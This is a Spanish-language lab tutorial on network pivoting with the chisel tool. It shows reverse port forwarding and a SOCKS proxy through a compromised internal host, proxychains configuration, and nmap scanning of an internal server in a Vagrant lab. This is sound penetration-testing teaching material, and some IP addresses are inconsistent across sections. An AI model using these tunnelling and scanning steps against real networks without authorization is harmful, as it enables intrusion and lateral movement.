# Pivoting con Chisel

Chisel, escrito en go, permite realizar túneles TCP/UDP rápidos con las siguientes características:

  * Un único ejecutable que incluye tanto al cliente como al servidor.
  * Conexiones cifradas mediante SSH.
  * El servidor permite conexiones SOCKS5.

## ¿Para qué lo queremos?

Imagina que ganamos acceso a una máquina dentro de una organización. Normalmente, dicha máquina está conectada a una red privada, protegida por NAT y cortafuegos a la que sólo se puede acceder desde dentro:

![img1.png](img/img1.png)

Quizás te suenen los túneles SSH en los que empleas una máquina (en este caso, el servidor 1 que comprometes inicialmente) como pivot para moverte a la red interna. Sin embargo, chisel es más adecuado porque:

  * Está especialmente diseñado para esto e implementa funciones y mejoras específicas.
  * No dependes de que tengas acceso ssh a la máquina pivot.

## Nuestro escenario

Vamos a explicar el uso de chisel en el siguiente escenario:
![img2.png](img/img2.png)

Imagina que, a través de alguna vulnerabilidad de las que hemos visto ya en clase, hemos comprometido la máquina **pivot**, y tenemos una shell en la misma. Dicha máquina, está conectado a una red interna. Lo normal a partir de aquí es hacer una enumeración interna para detectar otras máquinas en dicha red.

Imagina que hemos encontrado la máquina **server**, con IP **192.168.57.30** y buscamos una manera cómoda de ponerla a prueba desde nuestro PC que se encuentra fuera de la red.

## Desplegar el laboratorio
Necesitamos vagrant y virtualbox instalado. Una vez lo tengas:
1. Haz `clone` del repositorio:
```bash
git clone https://github.com/pes130/explicacion-chisel.git
```
2. Entra al directorio:
```bash
cd explicacion-chisel
```
3. Despliégalo con vagrant:
```bash
vagrant up
```

Una vez que termines, destruye el laboratorio con:
```bash
vagrant destroy -f
```

-----

## 1\. Modo puerto a puerto

  * **Premisa:** desde el auditor queremos acceder al puerto 80 del server.
  * **Problema:** El server está en una red interna a la que no tienes acceso desde fuera.

**¿Qué vamos a hacer?**
Usar la máquina pivot (máquina interna comprometida) que tiene acceso al servidor interno, y a nosotros (shell reversa).

**¿Cómo?**
Iniciamos en el auditor chisel en modo server: para que el cliente se conecte a nosotros evitando así tener que atravesar nat, cortafuegos. El pivot actuará como cliente chisel y puente entre el server y el auditor.


**Pasos:**

1.  **En auditor**, inicia chisel en modo server, en el puerto 9999:

<!-- end list -->

```bash
$ ./chisel server -p 9999 --reverse -v
08:45:12 server: Reverse tunnelling enabled
08:45:12 server: Fingerprint 8g0n4D304Mz7qpcYKce917orMvkMlRYFpXH/K1L80yY=
08:45:12 server: Listening on http://0.0.0.0:9999
```

  * **-p 9999**: puerto que ponemos a la escucha para que se conecte a nosotros el cliente chisel.
  * **--reverse**: túnel para remote port forwarding. Ojo aquí:
      * **Sin --reverse:** el Cliente conecta al Server y dice: "Ábreme un puerto en mi máquina (el cliente) que conecte a algo que tú (el server) ves". Para que el Cliente acceda a cosas que están detrás del Server.
      * **Con --reverse:** el Cliente conecta al Server y dice: "Oye Server, te voy a abrir un puerto en tu propia máquina (tu localhost) que viaje por el túnel hasta mi red interna". Para que tú (Auditor/Kali) puedas llegar a lo que hay detrás de la víctima.

<!-- end list -->

2.  **En pivot**, arrancamos chisel en modo cliente. Ten en cuenta que chisel actuará aquí como una especie de tubería que conecte el puerto 8080 del server chisel (el auditor o atacante) con el puerto 80 del servidor (192.168.57.230).

<!-- end list -->

```bash
vagrant@pivot:~$ ./chisel client 192.168.56.240:9999 R:8080:192.168.57.230:80
2026/03/13 12:54:19 client: Connecting to ws://192.168.56.240:9999
2026/03/13 12:54:19 client: Connected (Latency 1.677738ms)
```

**Donde:**

  * **192.168.56.240:9999**: ip:puerto donde está escuchando el servidor chisel (el auditor / atacante).
  * **R:8080:** indica al server chisel (auditor / atacante) que se ponga a la escucha en su puerto 8080/tcp. También vale poner `R:127.0.0.1:8080` para que el server chisel abra el puerto en local. La **R** significa reverse.
  * **192.168.57.230:80:** le indica al cliente chisel que el tráfico recibido por el túnel (procedente del 8080 del auditor) lo envíe al 80 de 192.168.57.230 (el servidor http del server).

Interesante aquí hacer en **pivot**:

```bash
netstat -putan | grep chisel
```

El resultado:

```text
tcp 0 0 192.168.56.240:34568 192.168.56.230:9999 ESTABLISHED 15306/./chisel
```

Y si hacemos un `ss -ltn` en el **auditor**:

| State | Recv-Q | Send-Q | Local Address: Port | Peer Address: Port |
| :--- | :--- | :--- | :--- | :--- |
| LISTEN | 4096 | 0 | 127.0.0.1:43719 | 0.0.0.0:\* |
| LISTEN | 0 | 4096 | \*:8080 | |
| LISTEN | 4096 | 0 | \*:9999 | \*\*\* |

3.  Para probarlo, hacemos desde auditor un curl a 127.0.0.1:8080:

<!-- end list -->

```bash
$ curl http://127.0.0.1:8080
<html>
<head>
<title>Sitio web en 192.168.57.230</title>
</head>
<body>
<h1>Mi Sitio Web</h1>
Est&aacute;s en 192.168.57.230
</body>
</html>
```

**Conclusión:** A través del pivot o máquina comprometida, hemos conectado el puerto local del auditor 8080 con el 80 de una máquina interna (server).

-----

## 2\. Modo proxy SOCKS

Lo anterior está bien, pero tengo que hacer un túnel para cada puerto. ¿Se podría hacer algo para tener acceso a todos los puertos? Se puede.

La máquina server tiene 3 puertos expuestos: 22, 80 y 443. Vamos a conseguir que con una ejecución de chisel tengamos acceso a todos.

1.  **En auditor**, inicia chisel en modo server, en el puerto 9999. Igual que antes:

<!-- end list -->

```bash
$ ./chisel server -p 9999 --reverse -v
```

2.  **El pivot** crea un proxy dinámico. En lugar de especificar un puerto del Server, le pide al auditor que cree un proxy SOCKS (proxy a nivel de capa de transporte):

<!-- end list -->

```bash
vagrant@pivot:~$ ./chisel client 192.168.56.240:9999 R:socks
```

Esto abre un proxy SOCKS en el puerto 1080 del auditor. Si ejecutas `ss -ltn`, puedes verlo:

| State | Recv-Q | Send-Q | Local Address: Port | Peer Address: Port |
| :--- | :--- | :--- | :--- | :--- |
| LISTEN | 0 | 4096 | 127.0.0.1:42429 | 0.0.0.0:\* |
| LISTEN | 0 | 4096 | 127.0.0.1:1080 | 0.0.0.0:\* |
| LISTEN | 0 | 4096 | \*:9999 | |

3.  Para poder usar desde el auditor este proxy, usaremos **proxychains**. Pero antes, hemos de indicarle que use nuestro recién creado proxy. Para ello, edita el fichero:

<!-- end list -->

```bash
$ sudo nano /etc/proxychains4.conf
```

4.  Y añade al final:

<!-- end list -->

```text
[ProxyList]
127.0.0.1 9050
#socks5
socks5 127.0.0.1 1080
```

5.  Ahora, desde tu máquina auditor, puedes acceder a cualquier puerto de cualquier máquina de la red interna (a lo que tenga acceso pivot), simplemente anteponiendo proxychains:

<!-- end list -->

```bash
$ proxychains curl http://192.168.57.230
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Dynamic chain OK
127.0.0.1:1080
192.168.57.230:80
<html>
<head>
<title>Sitio web en 192.168.57.230</title>
</head>
<body>
<h1>Mi Sitio Web</h1>
Est&aacute;s en 192.168.57.230
</body>
</html>
```

Con https (puerto 443), igual:

```bash
$ proxychains curl -k https://192.168.57.230
```

Un **nmap**:

```bash
$ sudo proxychains nmap -sS -p- -v -n --max-parallelism 1 --max-rtt-timeout 5s 192.168.57.230
```

**Ojo con nmap\!\!\!** a veces va más rápido de lo que proxychains puede manejar, y en base a experiencia empírica, te recomiendo:

1.  Ejecutarlo como sudo y con `-sS` (half tcp scan).
2.  `--max-parallelism 1`
3.  `--max-rtt-timeout 5s`

**Proceso de tu petición con el proxy socks:**

1.  **Auditor (Terminal):** Ejecutas la petición (ej. proxychains curl).
2.  **Librería Proxychains:** Intercepta la petición de conexión.
3.  **Localhost:** La librería envía esos datos al puerto 1080 del propio Auditor.
4.  **Chisel Server (Auditor):** Recibe los datos en el 1080 y los manda por el túnel (puerto 9999) hacia el Pivot.
5.  **Chisel Client (Pivot):** Recibe el paquete y lanza la conexión real hacia el destino interno.
6.  **Respuesta:** El camino se hace a la inversa.

## Descargar chisel

Puedes descargar chisel directamente con wget de github:

```bash
wget -O /home/vagrant/chisel.gz https://github.com/jpillora/chisel/releases/download/v1.11.5/chisel_1.11.5_linux_amd64.gz
```
